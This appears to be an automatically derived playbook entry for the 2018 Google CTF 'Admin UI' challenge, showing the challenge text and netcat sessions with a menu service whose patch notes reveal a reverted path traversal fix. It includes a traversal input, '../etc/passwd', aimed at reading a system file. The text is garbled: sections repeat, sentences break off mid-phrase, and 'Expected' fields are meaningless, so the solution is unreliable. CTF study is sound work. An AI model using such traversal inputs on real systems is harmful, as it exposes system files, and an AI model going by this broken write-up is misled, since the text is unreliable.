# ADMIN UI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65D2B6C6E7F3EF2E`
> Repository: Dvd848/CTFs
> Original path: 2018_GoogleCTF_BQ/Admin_UI.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2018 GoogleCTF BQ
**Difficulty:** 

## Description

The command you just found removed the Foobanizer 9000 from the DMZ. While scanning the network, you find a weird device called Tempo-a-matic. According to a Google search it's a smart home temperature control experience. The management interface looks like a nest of bugs. You also stumble over some gossip on the dark net about bug hunters finding some vulnerabilities and because the vendor didn't have a bug bounty program, they were sold for US$3.49 a piece. Do some black box testing here, it'll go well with your hat. nc mngmnt-iface.ctfcompetition.com 1337

## Concept

The command you just found removed the Foobanizer 9000 from the DMZ. While scanning the network, you find a weird device called Tempo-a-matic. According to a Google search it's a smart home temperature control experience. The management interface looks like a nest of bugs. You also stumble over some gossip on the dark net about bug hunters finding some vulnerabilities and because the vendor didn't have a bug bounty program, they were sold for US$3.49 a piece. Do some black box testing here, it'll go well with your hat. nc mngmnt-iface.ctfcompetition.com 1337

## Objective

Reproduce the documented solution for ADMIN UI and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)

## Tools

netcat, file

## Phases

### exploitation: Solution:

Connecting to the provided server provides us the following service: Let's read the release notes: So version 0.2 fixed a path traversal vulnerability and version 0.3 reverted the fix. Let's start looking for a known file: === Management Interface === 1) Service access 2) Read EULA/patch notes 3) Quit 2 The following patchnotes were found: Version0.2 Version0.3 Which patchnotes should be shown? ../etc/passwd Error: No such file or directory === Management Interface === 1) Service access 2) Read

Documented artifact:
root@kali:/media/sf_CTFs/google/adminui# nc mngmnt-iface.ctfcompetition.com 1337
=== Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit

**Expected:** shown? .

### exploitation: Solution: (command 2)

Connecting to the provided server provides us the following service: Let's read the release notes: So version 0.2 fixed a path traversal vulnerability and version 0.3 reverted the fix. Let's start looking for a known file: === Management Interface === 1) Service access 2) Read EULA/patch notes 3) Quit 2 The following patchnotes were found: Version0.2 Version0.3 Which patchnotes should be shown? ../etc/passwd Error: No such file or directory === Management Interface === 1) Service access 2) Read

Documented artifact:
root@kali:/media/sf_CTFs/google/adminui# nc mngmnt-iface.ctfcompetition.com 1337
=== Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit
2
The following patchnotes were found:
 - Version0.2
 - Version0.3
Which patchnotes should be shown?
Version0.2
# Release 0.2
 - Updated library X to version 0.Y
 - Fixed path traversal bug
 - Improved the UX
=== Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit
2
The following patchnotes were found:
 - Version0.2
 - Version0.3
Which patchnotes should be shown?
Version0.3
# Version 0.3
 - Rollback of version 0.2 because of random reasons
 - Blah Blah
 - Fix random reboots at 2:32 every second Friday when it's new-moon.
=== Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit

**Expected:** shown? .

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_GoogleCTF_BQ/Admin_UI.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
